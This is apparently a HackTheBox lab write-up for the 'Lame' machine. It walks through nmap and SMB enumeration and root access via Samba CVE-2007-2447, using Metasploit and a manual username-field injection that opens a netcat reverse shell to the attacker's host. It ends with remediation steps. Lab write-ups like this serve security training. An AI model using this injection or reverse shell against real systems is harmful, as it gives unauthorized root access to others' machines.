# 🟩 HackTheBox — Lame

**Difficulty:** Easy  
**OS:** Linux  
**Category:** Network Exploitation  
**Techniques:** Samba CVE-2007-2447, usermap_script, Metasploit

---

## 📋 Summary

Lame is one of the first HackTheBox machines released and a classic introduction to exploitation. A vulnerable Samba version allows remote code execution via the `username map script` option, landing a root shell directly.

---

## 🔍 Step 1 — Reconnaissance

```bash
nmap -sV -sC -A -p- <TARGET_IP>
```

**Results:**
```
21/tcp  - FTP  vsftpd 2.3.4
22/tcp  - SSH  OpenSSH 4.7p1
139/tcp - Samba smbd 3.X - 4.X
445/tcp - Samba smbd 3.0.20-Debian
```

Note: vsftpd 2.3.4 has a backdoor (CVE-2011-2523) but it's already patched here. Focus on Samba.

---

## 🔍 Step 2 — Enumeration

```bash
smbclient -L //<TARGET_IP>/ -N
```

**Shares:**
```
ADMIN$    - No access
IPC$      - IPC Service
tmp       - oh noes! (READ/WRITE)
```

Check Samba version: `3.0.20` — Vulnerable to CVE-2007-2447.

---

## 💥 Step 3 — Exploitation

**CVE-2007-2447** — Samba `username map script` allows injection of shell commands through the username field.

Using Metasploit:

```bash
msfconsole

use exploit/multi/samba/usermap_script
set RHOSTS <TARGET_IP>
set LHOST <YOUR_IP>
run
```

Shell received:

```bash
whoami
# root
```

Direct root — no privilege escalation needed.

---

## 🔑 Step 4 — Flags

```bash
cat /home/makis/user.txt
cat /root/root.txt
```

---

## 🚩 Flags

| Flag | Location |
|------|----------|
| User | `/home/makis/user.txt` |
| Root | `/root/root.txt` |

---

## Manual Exploitation (Without Metasploit)

The injection works by putting a shell command in the Samba username field:

```bash
smbclient //<TARGET_IP>/tmp -N
smb: \> logon "/=`nohup nc -e /bin/bash <YOUR_IP> 4444`"
```

Set up listener first:
```bash
nc -lvnp 4444
```

---

## 🛡️ Remediation

- Upgrade Samba to a patched version (3.0.25c or later)
- Disable `username map script` in `smb.conf` if not needed
- Apply principle of least privilege to Samba shares
- Regularly audit running service versions against CVE databases